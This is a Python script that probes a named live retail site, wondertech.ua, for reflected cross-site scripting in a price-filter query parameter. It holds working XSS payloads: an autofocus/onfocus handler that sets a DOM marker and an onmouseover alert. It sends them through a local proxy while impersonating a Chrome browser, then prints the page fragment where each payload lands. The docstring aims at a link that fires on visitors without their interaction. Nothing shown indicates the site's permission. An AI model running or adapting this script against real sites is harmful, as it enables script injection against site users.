#!/usr/bin/env python3
"""Is the price-filter reflection reachable by GET, and does a real JS payload survive?

Acunetix reached it with POST /katalog/manufacturers/cooyee. If GET also reflects,
the XSS is directly linkable and needs no attacker-hosted form. The second check
uses autofocus+onfocus, which fires without the victim touching anything, and a
payload that leaves a DOM marker instead of a dialog so it can be verified later.
"""
import re
import sys
import time

from curl_cffi import requests as cr

PROXY = "http://127.0.0.1:9059"
PARAM = "extra_fields_sl[export_84][max]"
BASE = "https://wondertech.ua/katalog/manufacturers/cooyee"

CASES = [
    ("get_plain_marker", {"value": '11/2011"wx7q1z"'}),
    ("get_js_payload", {"value": '11/2011"autofocus onfocus=document.body.dataset.pwned=1 x="'}),
    ("get_alert_payload", {"value": '11/2011"onmouseover=alert(1) x="'}),
]


def send(params_url, tries=4):
    last = ""
    for attempt in range(tries):
        try:
            r = cr.get(params_url, impersonate="chrome124",
                       proxies={"http": PROXY, "https": PROXY},
                       timeout=45, allow_redirects=False)
            return r.status_code, r.content or b"", ""
        except Exception as exc:
            last = "%s: %s" % (type(exc).__name__, str(exc)[:110])
            time.sleep(2 + 2 * attempt)
    return 0, b"", last


for label, val in CASES:
    # build the query manually so the raw quote is not re-encoded by dict handling
    url = "%s?%s=%s" % (BASE, PARAM, val["value"])
    print("\n" + "=" * 70)
    print("### %s" % label)
    print("  url  : %s" % url)
    status, body, err = send(url)
    html = body.decode("utf-8", "replace")
    print("  status=%s size=%d%s" % (status, len(body), ("  ERR=" + err) if err else ""))
    token = "wx7q1z" if "wx7q1z" in html else ("pwned" if "pwned" in html else "alert(1)")
    print("  token '%s' seen %d time(s)" % (token, html.count(token)))
    idx = html.find(token)
    if idx >= 0:
        start = html.rfind("<", 0, idx)
        end = html.find(">", idx)
        tag = re.sub(r"\s+", " ", html[start:end + 1]) if start >= 0 and end >= 0 else "(no tag)"
        print("  sink : %s" % tag[:420])
    else:
        print("  -> parameter not reflected via GET")
